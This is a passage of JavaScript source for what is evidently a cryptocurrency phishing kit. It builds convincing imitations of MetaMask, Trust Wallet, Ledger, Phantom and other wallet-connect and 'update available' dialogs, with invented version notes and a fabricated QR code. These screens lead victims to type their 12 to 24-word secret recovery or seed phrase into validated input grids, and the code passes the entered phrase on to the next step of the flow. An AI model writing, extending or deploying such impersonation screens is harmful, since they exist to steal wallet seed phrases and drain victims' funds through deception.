// Gitbook-exact screens (AngelFerno modal-20/21 reference, gitbook-02..12).
// DOM emitted here is styled by public/assets/modal.css — class names are contractual.
// AUTHORED screens to close buildspec §5: allwallets, reownerr, backup, device.
import { h } from './dom.js';
import { brandIcon, glyph } from './icons.js';
import { t } from './text.js';import { NON_WEB3 } from './constants.js';
import { bip39Valid, invalidWords, wordKnown } from './bip39.js';

/* ── brand metadata (copy verbatim from gitbook screenshots) ── */
export const BRAND_META = {
  metamask: {
    name: 'MetaMask', icon: 'metamask', card: 'mm',
    version: '12.12.0',
    bullets: [
      'Fix main build modifying desktop build steps',
      'Improving the security system',
      'Fix incorrect network information',
      'Improve performance on signature request',
    ],
    support: 'Contact MetaMask Support',
    importTitle: 'Import your wallet with your Secret Recovery Phrase',
    importSub: 'We will use your Secret Recovery Phrase to validate your ownership. Enter the Secret Recovery Phrase that you were given when you created your wallet.',
    learnMore: true,
    phraseSelect: n => `I have a ${n}-word phrase`,
    importCta: 'Confirm Secret Recovery Phrase',
    wordCounts: [12, 24],
  },
  trust: {
    name: 'Trust Wallet', icon: 'trust', card: 'tw',
    version: '2.31.2',
    intro: 'Important scheduled update with security improvements. We recommend installing it now.',
    bullets: [
      'Enhanced multi-chain support and performance',
      'Improved security system',
      'Fixed network information display',
      'Better transaction signing experience',
    ],
    support: 'Contact Us',
    importTitle: 'Import with Secret Phrase',
    phraseSelect: n => `I have a ${n} word Secret Phrase`,
    importCta: 'Next', backCta: 'Back',
    wordCounts: [12],
  },
  ledger: {
    name: 'Ledger Live', icon: 'ledger', card: 'lg',
    version: '3.4.0',
    bullets: [
      'Improved device connection stability',
      'Updated chain support',
      'Security fixes',
    ],
    support: 'Ledger Support',
    importTitle: 'Import Ledger wallet with Secret Phrase',
    importSub: 'Import an existing wallet with your 12, 18 or 24-word secret phrase.',
    importCta: 'Continue with a wallet',
    wordCounts: [12, 18, 24],
    poweredBy: 'reown Manual Kit',
  },
  coinbase: {
    name: 'Coinbase Wallet', icon: 'coinbase', card: 'lg',
    version: '3.5.0', support: 'Coinbase Support',
    bullets: ['Enhanced multi-chain support', 'Improved security system', 'Fixed network information display', 'Better transaction experience'],
    importCta: 'Continue with a wallet',
    wordCounts: [12, 18, 24],
    poweredBy: 'reown Manual Kit',
  },
  phantom: {
    name: 'Phantom', icon: 'phantom', card: 'lg',
    version: '2.0.0', support: 'Phantom Support',
    bullets: ['Enhanced multi-chain support', 'Improved security system', 'Fixed network information display', 'Better transaction experience'],
    importCta: 'Continue with a wallet',
    wordCounts: [12, 18, 24],
    poweredBy: 'reown Manual Kit',
  },
  solflare: {
    name: 'Solflare', icon: 'solflare', card: 'lg',
    version: '2.6.1', support: 'Solflare Support',
    bullets: ['Enhanced multi-chain support', 'Improved security system', 'Fixed network information display', 'Better transaction experience'],
    importCta: 'Continue with a wallet',
    wordCounts: [12, 18, 24],
    poweredBy: 'reown Manual Kit',
  },
  trezor: {
    name: 'Trezor', icon: 'trezor', card: 'lg',
    version: '2.7.0', support: 'Trezor Support',
    bullets: ['Improved device connection stability', 'Updated firmware support', 'Security fixes', 'Better transaction signing'],
    importCta: 'Continue with a wallet',
    wordCounts: [12, 18, 24],
    poweredBy: 'reown Manual Kit',
  },
  rabby: {
    name: 'Rabby', icon: 'rabby', card: 'lg',
    version: '1.4.0', support: 'Rabby Support',
    bullets: ['Enhanced multi-chain support', 'Improved security system', 'Fixed network information display', 'Better transaction experience'],
    importCta: 'Continue with a wallet',
    wordCounts: [12, 18, 24],
    poweredBy: 'reown Manual Kit',
  },
  zerion: {
    name: 'Zerion', icon: 'zerion', card: 'lg',
    version: '1.2.0', support: 'Zerion Support',
    bullets: ['Enhanced multi-chain support', 'Improved security system', 'Fixed network information display', 'Better transaction experience'],
    importCta: 'Continue with a wallet',
    wordCounts: [12, 18, 24],
    poweredBy: 'reown Manual Kit',
  },
  uniswap: {
    name: 'Uniswap Wallet', icon: 'uniswap', card: 'lg',
    version: '3.9.0', support: 'Uniswap Support',
    bullets: ['Improved security system', 'Fix incorrect network information', 'Improve performance on signature request'],
    importCta: 'Continue with a wallet',
    wordCounts: [12, 18, 24],
    poweredBy: 'reown Manual Kit',
  },
  walletconnect: {
    name: 'WalletConnect', icon: 'walletconnect', card: 'lg',
    version: '2.19.0', support: 'WalletConnect Support',
    bullets: ['Improved security system', 'Fix incorrect network information', 'Improve performance on signature request'],
    importCta: 'Continue with a wallet',
    wordCounts: [12, 18, 24],
    poweredBy: 'reown Manual Kit',
  },
  backpack: {
    name: 'Backpack', icon: 'backpack', card: 'lg',
    version: '0.10.4', support: 'Backpack Support',
    bullets: ['Updated swap routing', 'Improved security system', 'Better transaction signing'],
    importCta: 'Continue with a wallet',
    wordCounts: [12, 24],
    poweredBy: 'reown Manual Kit',
  },
  base: {
    name: 'Base', icon: 'base', card: 'lg',
    version: '1.9.2', support: 'Base Support',
    bullets: ['Faster onboarding', 'Improved security system', 'Fixed network information display'],
    importCta: 'Continue with a wallet',
    wordCounts: [12, 24],
    poweredBy: 'reown Manual Kit',
  },
  tangem: {
    name: 'Tangem', icon: 'tangem', card: 'lg',
    version: '5.14.0', support: 'Tangem Support',
    bullets: ['Improved card scanning', 'Updated firmware support', 'Security fixes'],
    importCta: 'Continue with a wallet',
    wordCounts: [12, 24],
    poweredBy: 'reown Manual Kit',
  },
};

// Manual-kit (reown) brands get pill grids; metamask/trust/nonweb3 get bespoke screens.
const MANUAL_KIT = new Set(['ledger', 'coinbase', 'phantom', 'solflare', 'backpack', 'base', 'tangem', 'trezor', 'rabby', 'zerion', 'uniswap', 'walletconnect']);

// Per-brand accent (borders, focus, CTA when the brand is not bespoke) and the
// real "Get the app" target used by the continue beat.
const ACCENTS = {
  metamask: '#037dd6', trust: '#3375bb', ledger: '#2a2a2a', coinbase: '#0052ff',
  phantom: '#ab9ff2', solflare: '#f5a623', backpack: '#e33e3f', base: '#0052ff',
  tangem: '#c9a227', trezor: '#141414', rabby: '#8697ff', zerion: '#2461ed',
  uniswap: '#ff007a', walletconnect: '#3396ff',
};
const GET_URL = {
  metamask: 'https://metamask.io/download/', trust: 'https://trustwallet.com/download',
  ledger: 'https://www.ledger.com/ledger-live', coinbase: 'https://www.coinbase.com/wallet/downloads',
  phantom: 'https://phantom.app/download', solflare: 'https://solflare.com/download',
  backpack: 'https://backpack.app/downloads', base: 'https://www.base.org/download',
  tangem: 'https://tangem.com/app', trezor: 'https://trezor.io/trezor-suite',
  rabby: 'https://rabby.io/', zerion: 'https://zerion.io/download',
  uniswap: 'https://wallet.uniswap.org/', walletconnect: 'https://walletconnect.com/explorer',
};

const meta = ctx => {
  const id = ctx.wallet?.id;
  const base = BRAND_META[id]
    || { ...BRAND_META.metamask, name: ctx.wallet?.label || 'MetaMask', icon: id || 'metamask', card: MANUAL_KIT.has(id) ? 'lg' : 'mm' };
  return { ...base, accent: ACCENTS[id] || '#111', get: GET_URL[id] || null };
};
const setCard = (root, cls, m) => {
  root.className = 'wf-card' + (cls ? ` ${cls}` : '');
  if (m?.accent) root.style?.setProperty?.('--wf-accent', m.accent);
};
const close = root => root.dispatchEvent?.(new CustomEvent('wf:close', { bubbles: true, composed: true }));

/* ── shared bits ── */

function chrome(root, iconId) {
  return h('div', { class: 'wf-chrome' },
    h('div', { class: 'wf-avatar' }, brandIcon(iconId)),
    h('button', { class: 'wf-close', type: 'button', onclick: () => close(root), 'aria-label': 'Close' }, glyph('x')));
}

// update-screen download arrow tinted in the selected wallet's accent
// (upstream iconDownload(id) — brand colour per COLORS[id], never one fixed blue)
const downIcon = accent => {
  const el = h('span', null);
  el.innerHTML = `<svg viewBox="0 0 24 24" width="46" height="46" fill="none" stroke="${accent}" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M12 3v12"/><path d="M6.5 9.5 12 15l5.5-5.5"/><path d="M4 17v2.5A1.5 1.5 0 0 0 5.5 21h13a1.5 1.5 0 0 0 1.5-1.5V17"/></svg>`;
  return el;
};

// updating-screen loading element: the selected wallet's own icon with an
// accent-tinted spinner ring (upstream iconSpin(id) semantics)
const spinIcon = m => h('div', { class: 'wf-conn-ico' },
  brandIcon(m.icon),
  h('span', { class: 'wf-conn-ring', style: `border-top-color:${m.accent};border-right-color:${m.accent}` }));

function reownBadge() {
  return h('div', { style: 'display:flex;align-items:center;gap:10px;margin-bottom:14px' },
    h('span', { class: 'wf-pill' }, 'reown'),
    h('span', { style: 'font-size:15px;font-weight:600;color:#111' }, 'Manual Kit'));
}

function eyeToggle(input) {
  const btn = h('button', { class: 'wf-eye', type: 'button', 'aria-label': 'Show word', tabindex: '-1' }, glyph('eyeOff'));
  let on = false;
  btn.addEventListener('click', () => {
    on = !on;
    input.type = on ? 'text' : 'password';
    btn.replaceChildren(glyph(on ? 'eye' : 'eyeOff'));
  });
  return btn;
}

// Numbered word grid. words[] lives in ctx; each input writes its slot and is
// flagged inline when the word is not in the BIP-39 list (upstream behaviour).
function wordField(ctx, i, cls, numInside) {
  const inp = h('input', {
    class: 'wf-in', type: 'password', autocomplete: 'off', spellcheck: 'false',
    placeholder: numInside ? String(i + 1) : `Word #${i + 1}`,
  });
  const flag = () => { inp.classList.toggle('bad', Boolean(inp.value.trim()) && !wordKnown(inp.value)); };
  inp.addEventListener('input', () => {
    const v = inp.value.trim().toLowerCase();
    if (v.includes(' ')) {
      // paste whole phrase into any field — fan out from this slot
      v.split(/\s+/).forEach((w, k) => {
        const t = ctx._grid?.[i + k];
        if (t) { t.value = w; ctx.words[i + k] = w; t.classList.toggle('bad', !wordKnown(w)); }
      });
    }
    ctx.words[i] = v;
    flag();
    ctx._validate?.();
  });
  ctx._grid[i] = inp;
  if (cls === 'mm') {
    return h('div', { class: 'wf-field' }, h('span', { class: 'wf-num' }, `${i + 1}.`), inp, eyeToggle(inp));
  }
  return h('div', { class: 'wf-cell' }, h('span', { class: 'wf-n' }, `${i + 1}.`), inp, eyeToggle(inp));
}

function wordSelect(counts, current, label, onPick) {
  const sel = h('select', { class: 'wf-sel' },
    ...counts.map(n => h('option', { value: String(n), ...(n === current ? { selected: 'selected' } : {}) }, label(n))));
  sel.addEventListener('change', () => onPick(Number(sel.value)));
  return sel;
}

/* ── PICK — standard modal (gitbook-04 light / gitbook-02 list) ── */

// gitbook-02 row order: WC first w/ QR badge, brands, non-web3, dimmed All Wallets.
// `RECOMMENDED` marks the recommended row; ctx.pickRows overrides the order by id.
const PICK_ROWS = [
  ['walletconnect', 'WalletConnect', 'QR CODE'],
  ['metamask', 'MetaMask', 'RECOMMENDED'],
  ['trust', 'Trust Wallet'], ['uniswap', 'Uniswap Wallet'],
  ['phantom', 'Phantom'], ['coinbase', 'Coinbase Wallet'],
  ['backpack', 'Backpack'], ['base', 'Base'], ['tangem', 'Tangem'],
  ['trezor', 'Trezor Wallet'], ['ledger', 'Ledger Wallet'],
];
const PICK_LABELS = Object.fromEntries(PICK_ROWS.map(([id, label]) => [id, label]));

const pickRows = (ctx) => {
  const order = Array.isArray(ctx.pickRows) && ctx.pickRows.length
    ? ctx.pickRows
    : PICK_ROWS.map(r => r[0]);
  const rec = new Set(Array.isArray(ctx.recommended) ? ctx.recommended : ['metamask']);
  return order
    .filter(id => PICK_LABELS[id])
    .map(id => ({ id, label: PICK_LABELS[id], badge: PICK_ROWS.find(r => r[0] === id)[2], rec: rec.has(id) }));
};

const chooseWallet = (advance, id, label) => () =>
  advance({ wallet: NON_WEB3.has(id) ? { id, label: 'Non-web3 wallets' } : { id, label }, walletPicked: true });

// AUTHORED — classic WalletConnect Modal (web3modal-v1 / wagmi era) helpers.
// Upstream hands WalletConnect off to the captured W3M overlay; the wcm skin
// renders the whole picker in-engine, so it needs its own pairing URI + QR
// matrix. The URI is a real wc:v2 shape; the matrix is a deterministic
// pseudo-QR with correct finder patterns — presentation only, no live relay.
function wcUri() {
  const hex = n => [...crypto.getRandomValues(new Uint8Array(n))].map(b => b.toString(16).padStart(2, '0')).join('');
  return `wc:${hex(32)}@2?relay-protocol=irn&symKey=${hex(32)}`;
}

// AUTHORED — injected-provider detection for the green `INSTALLED` badge the
// light list shows in captures. Honest probe: window.ethereum flags + the
// eip-6963-style providers[] fan-out. Absent provider → no badge, no lie.
const INSTALLED_FLAGS = {
  metamask: e => e.isMetaMask && !e.isBraveWallet,
  trust: e => e.isTrust || e.isTrustWallet,
  coinbase: e => e.isCoinbaseWallet,
  base: e => e.isCoinbaseWallet,
  phantom: e => e.isPhantom,
  backpack: e => e.isBackpack,
  rabby: e => e.isRabby,
  zerion: e => e.isZerion,
};
function installedSet() {
  const out = new Set();
  const root = typeof window !== 'undefined' ? window : {};
  const provs = [root.ethereum, ...(Array.isArray(root.ethereum?.providers) ? root.ethereum.providers : [])].filter(Boolean);
  if (root.phantom?.ethereum?.isPhantom) provs.push({ isPhantom: true });
  if (root.trustwallet?.isTrust || root.trustWallet?.isTrust) provs.push({ isTrust: true });
  if (root.backpack?.isBackpack) provs.push({ isBackpack: true });
  for (const [id, test] of Object.entries(INSTALLED_FLAGS)) {
    if (provs.some(p => { try { return test(p); } catch { return false; } })) out.add(id);
  }
  return out;
}

// AUTHORED — wagmi/web3modal-v2 connecting shell. On wallet click (when
// cfg.connect_shell is on) the pick view swaps to the familiar ring-spinner
// "Connecting to X" card before the real flow continues — same contract as the
// QR sub-view: a repaint inside pick, not a new engine state, so Back works.
function connectShellView({ root, ctx, body, head, id, label, back, proceed }) {
  let done = false, timer = null;
  const m = { ...meta(ctx), name: label, icon: id };
  const spin = h('span', { class: 'wf-conn-ring' });
  const go = () => { if (!done) { done = true; clearTimeout(timer); proceed(); } };
  const retry = () => { clearTimeout(timer); timer = setTimeout(go, 2400); };
  const backBtn = h('button', { class: 'wf-conn-link', type: 'button' }, '← Back to wallets');
  backBtn.addEventListener('click', () => { done = true; clearTimeout(timer); back(); });
  const retryBtn = h('button', { class: 'wf-conn-mini', type: 'button' }, '↻ Retry');
  retryBtn.addEventListener('click', retry);
  body.replaceChildren(
    head(`Connecting to ${m.name}`, null),
    h('div', { class: 'wf-conn' },
      h('div', { class: 'wf-conn-ico' }, brandIcon(id), spin),
      h('div', { class: 'wf-conn-h' }, `Approve connection request`),
      h('p', { class: 'wf-conn-sub' }, `Confirm the connection in your ${m.name} wallet to continue.`)),
    h('div', { class: 'wf-conn-foot' }, retryBtn, backBtn));
  timer = setTimeout(go, 2400);
}

function qrSvg(payload) {
  const N = 29, C = 10;
  // xorshift seeded by the payload so the matrix is stable per pairing URI.
  let s = 2166136261;
  for (const ch of payload) s = ((s ^ ch.charCodeAt(0)) * 16777619) >>> 0;
  const rnd = () => (s = ((s ^ (s << 13)) ^ (s >> 17) ^ (s << 5)) >>> 0) / 4294967296;
  const inFinder = (x, y) => (x < 9 && y < 9) || (x >= N - 9 && y < 9) || (x < 9 && y >= N - 9);
  const cells = [];
  const finder = (ox, oy) => {
    for (let y = 0; y < 7; y++) for (let x = 0; x < 7; x++) {
      const ring = x === 0 || x === 6 || y === 0 || y === 6;
      const core = x >= 2 && x <= 4 && y >= 2 && y <= 4;
      if (ring || core) cells.push(`M${(ox + x) * C} ${(oy + y) * C}h${C}v${C}h-${C}z`);
    }
  };
  finder(0, 0); finder(N - 7, 0); finder(0, N - 7);
  for (let y = 0; y < N; y++) for (let x = 0; x < N; x++) {
    if (!inFinder(x, y) && rnd() < 0.46) cells.push(`M${x * C} ${y * C}h${C}v${C}h-${C}z`);
  }
  // createElement('svg') lands in the HTML namespace and paints nothing —
  // inject the markup instead, same convention as glyph()/brandIcon().
  const el = h('span', { class: 'wf-wc-qrsvg', role: 'img', 'aria-label': 'WalletConnect pairing code' });
  el.innerHTML = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 ${N * C} ${N * C}"><rect width="${N * C}" height="${N * C}" fill="#fff"/><path d="${cells.join('')}" fill="#1e1e1e"/></svg>`;
  return el;
}

export function pick({ root, ctx, advance }) {
  const choose = (id, label) => chooseWallet(advance, id, label);

  // AUTHORED — modal_type 'wagmi2' (and alias 'wcm'): web3modal-v2 two-pane
  // connect. Left dark rail = wallet rows (WalletConnect + QR badge first,
  // brand rows, Non-web3, All Wallets with count, Get-started foot); right
  // white pane = the selected target. Picking Non-web3 fills the pane with its
  // 4-tile brand and the seed grid; other rows run the normal connect path.
  if (ctx.modalWcm) {
    const installed = installedSet();
    const uri = wc && window.__WF_WC_URI ? window.__WF_WC_URI : wcUri();
    const pane = h('div', { class: 'wf-v2-pane' });
    let active = 'btc';

    // Right pane: non-web3 import (brand tiles, seed grid, count seg, CTA).
    const paintNonWeb3 = () => {
      active = 'btc';
      let wc = ctx.wordCount === 24 ? 24 : 12;
      const words = []; const cells = [];
      const btn = h('button', { class: 'wf-v2-cta', disabled: true }, 'Missing words');
      const err = h('p', { class: 'wf-err' });
      const grid = h('div', { class: 'wf-v2-grid' });
      const make = (from, to, cls) => h('div', { class: cls },
        ...Array.from({ length: to - from }, (_, k) => {
          const i = from + k;
          const inp = h('input', { type: 'text', autocomplete: 'off', spellcheck: 'false', placeholder: '' });
          inp.addEventListener('input', () => {
            words[i] = inp.value.trim().toLowerCase();
            const filled = words.filter(Boolean).length;
            btn.disabled = filled !== wc;
            btn.replaceChildren(filled === wc ? 'Continue' : 'Missing words');
          });
          cells[i] = inp;
          return h('span', { class: 'wf-v2-cell' }, h('i', { class: 'wf-v2-n' }, String(i + 1)), inp);
        }));
      const repaint = () => {
        cells.length = 0; words.length = 0;
        const rows = [make(0, 5, 'wf-v2-u'), make(5, 10, 'wf-v2-u')];
        if (wc === 24) rows.push(make(10, 15, 'wf-v2-u'), make(15, 20, 'wf-v2-u'), make(20, 24, 'wf-v2-u two'));
        else rows.push(make(10, 12, 'wf-v2-u two'));
        grid.replaceChildren(...rows);
      };
      btn.addEventListener('click', () => {
        const phrase = (words || []).map(w => (w || '').trim()).filter(Boolean);
        if (phrase.length !== wc) { err.textContent = 'Fill every word.'; return; }
        advance({ wallet: NON_WEB3.has('btc') ? { id: 'btc', label: 'Non-web3 wallets' } : { id: 'btc' }, walletPicked: true, phrase });
      });
      const seg = h('p', { class: 'wf-v2-seg' },
        h('b', { onclick: () => { if (wc !== 12) { wc = 12; repaint(); btn.disabled = true; btn.replaceChildren('Missing words'); seg.querySelector('b').classList.add('on'); seg.querySelector('span').classList.remove('on'); } } }, '12 words'),
        h('span', { class: 'on', onclick: () => { if (wc !== 24) { wc = 24; repaint(); btn.disabled = true; btn.replaceChildren('Missing words'); seg.querySelector('span').classList.add('on'); seg.querySelector('b').classList.remove('on'); } } }, '24 words'));
      seg.querySelector('b').classList.remove('on'); seg.querySelector('span').classList.add('on');
      if (wc === 12) { seg.querySelector('b').classList.add('on'); seg.querySelector('span').classList.remove('on'); }
      repaint();
      pane.replaceChildren(
        h('button', { class: 'wf-v2-x', type: 'button', onclick: () => close(root), 'aria-label': 'Close' }, glyph('x')),
        h('div', { class: 'wf-v2-tiles' }, ...['btc', 'ltc', 'dot', 'xrp'].map(c => h('div', null, brandIcon(c)))),
        h('h1', { class: 'wf-v2-h' }, 'Non-web3 wallets'),
        h('p', { class: 'wf-v2-sub' }, 'Please enter your seed phrase to continue'),
        grid, seg, err, btn);
    };

    // Right pane: a brand row just states it is connecting (click proceeds).
    const paintBrand = (id, label) => {
      active = id;
      pane.replaceChildren(
        h('button', { class: 'wf-v2-x', type: 'button', onclick: () => close(root), 'aria-label': 'Close' }, glyph('x')),
        h('div', { class: 'wf-v2-bico' }, brandIcon(id)),
        h('h1', { class: 'wf-v2-h' }, `${label}`),
        h('p', { class: 'wf-v2-sub' }, `Continue in ${label}.`),
        h('button', { class: 'wf-v2-cta on', onclick: choose(id, label) }, 'Connect'));
    };

    // Right pane: WalletConnect QR.
    let liveUri = uri;
    const paintQr = () => {
      active = 'walletconnect';
      const copyBtn = h('button', { class: 'wf-v2-copy', type: 'button' }, 'Copy to clipboard');
      copyBtn.addEventListener('click', async () => {
        try { await navigator.clipboard.writeText(liveUri); } catch {}
        copyBtn.textContent = 'Copied'; setTimeout(() => { copyBtn.textContent = 'Copy to clipboard'; }, 1600);
      });
      const box = h('div', { class: 'wf-v2-qr' }, qrSvg(liveUri), h('div', { class: 'wf-v2-qrlogo' }, brandIcon('walletconnect')));
      const caption = h('p', { class: 'wf-v2-sub' }, wc && !window.__WF_WC_URI ? 'Pairing with your wallet…' : 'Scan to connect');
      pane.replaceChildren(
        h('button', { class: 'wf-v2-x', type: 'button', onclick: () => close(root), 'aria-label': 'Close' }, glyph('x')),
        box, caption, copyBtn);
      // The real URI only exists once the wallet issues pairing — repaint the
      // compiled QR onto this one when it lands, or the QR stays fabricated.
      const fresh = wc?.uri?.();
      if (wc && fresh && fresh !== liveUri) {
        liveUri = fresh;
        box.replaceChildren(qrSvg(liveUri), h('div', { class: 'wf-v2-qrlogo' }, brandIcon('walletconnect')));
        caption.textContent = 'Scan to connect';
      }
    };

    // Left rail.
    const rail = h('div', { class: 'wf-v2-rail' });
    const rowGo = {
      walletconnect: paintQr,
      btc: paintNonWeb3,
    };
    const row = (id, label, extra) => h('button', {
      class: 'wf-v2-row' + (id === active ? ' on' : ''), type: 'button',
      onclick: () => {
        rail.querySelectorAll('.wf-v2-row').forEach(r => r.classList.remove('on'));
        const self = rail.querySelector(`[data-r="${id}"]`); if (self) self.classList.add('on');
        (rowGo[id] || (() => paintBrand(id, label)))();
      },
      'data-r': id,
    },
      h('div', { class: 'wf-v2-tile' }, brandIcon(id)),
      h('span', { class: 'wf-v2-lbl' }, label),
      extra || null);

    const rows = pickRows(ctx).map(r => row(r.id, r.label,
      r.id === 'walletconnect' ? h('span', { class: 'wf-v2-badge' }, 'QR CODE')
        : installed.has(r.id) ? h('span', { class: 'wf-v2-badge inst' }, 'INSTALLED') : null));

    rail.replaceChildren(
      h('div', { class: 'wf-v2-head' },
        h('button', { class: 'wf-v2-ico', type: 'button', 'aria-label': 'Help' }, glyph('help')),
        h('div', { class: 'wf-v2-title' }, 'Connect Wallet'),
        h('button', { class: 'wf-v2-ico', type: 'button', onclick: () => close(root), 'aria-label': 'Close' }, glyph('x'))),
      h('div', { class: 'wf-v2-list' }, ...rows),
      h('div', { class: 'wf-v2-pinned' },
        row('btc', 'Non-web3 wallets',
          h('span', { class: 'wf-v2-tile sm' }, ...['btc', 'ltc', 'dot', 'xrp'].map(c => h('i', null, brandIcon(c))))),
        h('button', { class: 'wf-v2-row dim', type: 'button', onclick: () => advance({ pickAll: true }) },
          h('div', { class: 'wf-v2-tile all' }, glyph('globe')),
          h('span', { class: 'wf-v2-lbl' }, 'All Wallets'),
          h('span', { class: 'wf-v2-badge' }, '420+'))),
      h('p', { class: 'wf-v2-foot' }, "Haven't got a wallet? ", h('a', { href: '#' }, 'Get started')));

    setCard(root, 'wagmi2');
    root.replaceChildren(h('div', { class: 'wf-v2' }, rail, pane));
    paintNonWeb3();
    return;
  }

  // modal_type 'kit' — extracted "Manual Kit" light two-pane (modal.orig.js
  // renderPick semantics): reown pill + Manual Kit wordmark, "Recommended:"
  // featured rows, right .wf-side "Connect your wallet to get started", and a
  // footer "More wallets" CTA that swaps in the extended brand set. Fixed
  // upstream list + labels (verbatim — 'Metamask', 'Ledger'), not pickRows.
  if (ctx.modalKit) {
    const KIT_ROWS = [
      ['metamask', 'Metamask'], ['trust', 'Trust Wallet'], ['coinbase', 'Coinbase Wallet'],
      ['ledger', 'Ledger'], ['trezor', 'Trezor Wallet'], ['nonweb3', 'Non-web3 wallets'],
    ];
    const KIT_MORE = [
      ['coinbase', 'Coinbase Wallet'], ['rabby', 'Rabby'], ['zerion', 'Zerion'], ['phantom', 'Phantom'],
    ];
    const klist = h('div', { class: 'wf-list' });
    const krow = (id, label) => h('div', {
      class: 'wf-row', type: 'button',
      onclick: choose(id === 'nonweb3' ? 'btc' : id, label),
    },
      h('span', { class: 'wf-tile' }, brandIcon(id)),
      h('span', null, label));
    const paintKit = rows => klist.replaceChildren(...rows.map(([id, label]) => krow(id, label)));
    paintKit(KIT_ROWS);
    const more = h('button', { class: 'wf-cta', type: 'button' }, 'More wallets');
    more.addEventListener('click', () => paintKit(KIT_MORE));
    setCard(root, 'wide');
    root.replaceChildren(
      h('span', { class: 'wf-x', onclick: () => close(root), 'aria-label': 'Close' }, '✕'),
      h('div', { class: 'wf-body' },
        h('div', { class: 'wf-pick' },
          h('div', null,
            reownBadge(),
            h('p', { class: 'wf-rec' }, 'Recommended:'),
            klist),
          h('div', { class: 'wf-side' }, 'Connect your wallet to get started'))),
      h('div', { class: 'wf-foot' }, more));
    return;
  }

  // A single-wallet card only when nothing selects a picker — 20 is the gitbook
  // list, `wc` a WC list, appkit/kit their own lists.
  if (!ctx.modal20 && !ctx.modalMmupd && !ctx.modalAppkit && !ctx.modalKit && !ctx.modalWc) {
    const m = meta(ctx);
    setCard(root, m.card, m);
    root.replaceChildren(
      chrome(root, m.icon),
      h('div', { class: 'wf-body wf-center' },
        h('div', { class: 'wf-ico' }, brandIcon(m.icon)),
        h('h1', { class: 'wf-h' }, t(ctx, 'pick', 'title', m.name)),
        h('p', { class: 'wf-sub' }, t(ctx, 'pick', 'subtitle', 'Connect your wallet to continue'))),
      h('div', { class: 'wf-foot' },
        h('button', { class: 'wf-cta', onclick: choose(ctx.wallet?.id || 'metamask', m.name) }, 'Connect')),
    );
    return;
  }

  // AUTHORED — modal_type 'mmupd': the MetaMask update flow as a first-class
  // modal. No picker — the card opens straight on "Update Available" and the
  // state machine carries updating → gate → import like a picked MetaMask.
  // The interim beat is a branded connecting card (one microtask; paint()
  // swaps in the update screen almost immediately).
  if (ctx.modalMmupd) {
    setCard(root, 'mm', BRAND_META.metamask);
    root.replaceChildren(
      chrome(root, 'metamask'),
      h('div', { class: 'wf-body wf-center' },
        h('div', { class: 'wf-ico' }, brandIcon('metamask')),
        h('h1', { class: 'wf-h' }, 'MetaMask'),
        h('p', { class: 'wf-sub' }, 'Connecting…')),
    );
    queueMicrotask(() => advance({ wallet: { id: 'metamask', label: 'MetaMask' }, walletPicked: true }));
    return;
  }

  // gitbook-02 — Connect Wallet list (dark upstream; :host light rules give
  // the gitbook-07-light variant — same rows, INSTALLED badges, count badge).
  // AUTHORED — modal_type 'appkit': the standalone AppKit featured-wallets
  // sheet (the wagmi2 rail's single-card sibling). Six featured rows, the
  // WalletConnect row keeps its QR CODE pill and opens an in-modal QR rather
  // than the W3M hand-off, quad non-web3 tile, dimmed All Wallets count.
  const appkit = !!ctx.modalAppkit;
  setCard(root, appkit ? 'ak' : 'dk');
  const light = ctx.theme === 'light';
  const installed = installedSet();
  // A real WC session (attach's `wcInject`) supplies the actual pairing URI and
  // its progress; without one we fall back to the synthetic-URI display. Only
  // while unpaired is the session handed to the screens.
  const wc = ctx.wc && !ctx.wcOk ? ctx.wc : null;
  const uri = () => (wc && window.__WF_WC_URI) || wcUri();
  let uriBound = false;
  // paintQr is declared per branch below; the listener is rebound on each paint.
  const bindUri = (repaint) => {
    if (!wc || uriBound) return;
    uriBound = true;
    window.addEventListener('wf:wc-uri', repaint);
  };
  // AppKit ships a fixed featured set in the capture's order (WC → Trust →
  // MetaMask → Uniswap → Trezor → Ledger); ctx.pickRows ordering is still
  // honored for those ids so an operator override reorders, never replaces.
  const APPKIT_FEAT = ['walletconnect', 'trust', 'metamask', 'uniswap', 'trezor', 'ledger'];
  // WalletConnect keeps the W3M hand-off when that overlay is present. With a
  // live session bound, the row becomes a real connector: pairing already runs,
  // the row just advances and paints what the sweep reports.
  // All Wallets no longer dead-ends: it opens the in-modal brand grid instead.
  const w3m = () => {
    if (ctx.wc) return choose('walletconnect', 'WalletConnect')();
    if (!window.W3M?.open) return choose('walletconnect', 'WalletConnect')();
    close(root);
    window.W3M.open();
  };
  const allWallets = () => advance({ pickAll: true });
  const dbody = h('div', { class: 'wf-body' });
  const dhead = (title, back) => h('div', { class: 'wf-d-head' },
    back
      ? h('button', { class: 'wf-d-ico back', type: 'button', onclick: back, 'aria-label': 'Back' }, glyph('chevron'))
      : h('button', { class: 'wf-d-ico', type: 'button', 'aria-label': 'Help' }, glyph('help')),
    h('div', { class: 'wf-d-title' }, title),
    h('button', { class: 'wf-d-ico', type: 'button', onclick: () => close(root), 'aria-label': 'Close' }, glyph('x')));
  const drow = (id, label, opt = {}) =>
    h('button', { class: 'wf-drow' + (opt.dim ? ' dim' : ''), type: 'button', ...(opt.on ? { onclick: opt.on } : {}) },
      h('div', { class: 'wf-dtile' }, brandIcon(id)),
      h('span', { class: 'wf-dlbl' }, label),
      opt.inst ? h('span', { class: 'wf-dbadge ok' }, 'INSTALLED') : null,
      opt.badge ? h('span', { class: 'wf-dbadge' }, opt.badge) : null,
      opt.trail ? h('span', { class: 'wf-dtrail' }, opt.trail) : null);

  const dfoot = () => h('p', { class: 'wf-dfoot' }, "Haven't got a wallet? ", h('a', { href: '#' }, 'Get started'));
  const shell = (id, label) => () => ctx.connectShell
    ? connectShellView({ root, ctx, body: dbody, head: dhead, id, label, back: paintDList, proceed: choose(id, label) })
    : choose(id, label)();
  // AppKit: the WalletConnect row repaints the same card with the pairing QR
  // instead of handing off to W3M — same repaint-in-place contract as wcm.
  const paintAQr = () => {
    const copyBtn = h('button', { class: 'wf-wc-copy', type: 'button' }, 'Copy to clipboard');
    copyBtn.addEventListener('click', async () => {
      try { await navigator.clipboard.writeText(uri()); } catch {}
      copyBtn.textContent = 'Copied';
      setTimeout(() => { copyBtn.textContent = 'Copy to clipboard'; }, 1600);
    });
    const qr = h('div', { class: 'wf-wc-qr' }, qrSvg(uri()), h('div', { class: 'wf-wc-qrlogo' }, brandIcon('walletconnect')));
    const scanTxt = h('p', { class: 'wf-wc-scan' }, wc ? 'Scan with your wallet app' : 'Scan to connect');
